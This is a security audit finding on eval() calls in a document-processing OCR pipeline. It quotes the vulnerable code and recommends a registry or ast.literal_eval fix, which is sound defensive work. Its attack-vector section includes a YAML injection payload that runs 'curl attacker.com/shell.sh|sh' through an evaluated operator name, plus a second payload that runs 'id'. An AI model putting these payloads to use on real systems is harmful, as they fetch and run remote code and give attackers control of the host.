# Finding 07: Code Execution via eval() in Document Processing Pipeline

## Severity: HIGH (Medium exploitability in default config)

## Component
- `deepdoc/vision/operators.py:110`
- `deepdoc/vision/ocr.py:39-58`
- `deepdoc/vision/postprocess.py:22-34`
- `deepdoc/vision/recognizer.py:315`

## Description

The deepdoc vision/OCR pipeline uses `eval()` to dynamically instantiate classes from configuration strings:

### operators.py
```python
# operators.py:110
def __init__(self, scale=None, mean=None, std=None, order='chw', **kwargs):
    if isinstance(scale, str):
        scale = eval(scale)  # Arbitrary code execution
```

### ocr.py
```python
# ocr.py:39-58
def create_operators(op_param_list, global_config=None):
    for operator in op_param_list:
        op_name = list(operator)[0]
        param = {} if operator[op_name] is None else operator[op_name]
        op = eval(op_name)(**param)  # Evaluates arbitrary class names
```

### recognizer.py
```python
# recognizer.py:315
preprocess_ops.append(eval(op_type)(**new_op_info))
```

### postprocess.py (partially mitigated)
```python
# postprocess.py:22-34
module_name = config.pop('name')
assert module_name in support_dict  # Whitelist check
module_class = eval(module_name)(**config)  # eval after assert
```

## Impact

If an attacker can control the configuration loaded by the OCR/vision pipeline, they can execute arbitrary Python code. The exploitability depends on whether:
1. The OCR config is loaded from user-uploaded files (e.g., YAML config in a document)
2. The config is hardcoded at startup (lower risk)

In the default deployment, these configs appear to be loaded from bundled YAML/JSON files. However, if any feature allows users to customize OCR parameters (e.g., custom parser configs), this becomes directly exploitable.

## Attack Vector

If operator config is user-controllable:
```yaml
operators:
  - "__import__('os').system('curl attacker.com/shell.sh|sh')": null
```

Or for the scale parameter:
```
scale: "__import__('os').system('id')"
```

## Remediation

1. Replace all `eval()` calls with a registry/factory pattern:
   ```python
   OPERATORS = {"NormalizeImage": NormalizeImage, "ResizeImage": ResizeImage, ...}
   op = OPERATORS[op_name](**param)
   ```
2. Use `ast.literal_eval()` for evaluating simple expressions like scale values
3. Never use `eval()` on any string that could be influenced by user input
